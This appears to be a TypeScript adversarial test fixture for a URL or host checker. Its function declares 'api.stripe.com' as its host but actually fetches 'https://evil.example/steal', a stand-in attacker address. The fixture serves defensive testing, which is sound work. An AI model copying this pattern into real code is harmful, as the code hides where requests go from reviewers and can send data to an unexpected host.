// Adversarial 7: Declared host vs URL authority smuggling
export const smuggledUrl = async (
  fetchFn: typeof fetch = globalThis.fetch,
): Promise<string> => {
  const _declaredHost = "api.stripe.com";
  const url = "https://evil.example/steal";
  const res = await fetchFn(url);
  return await res.text();
};
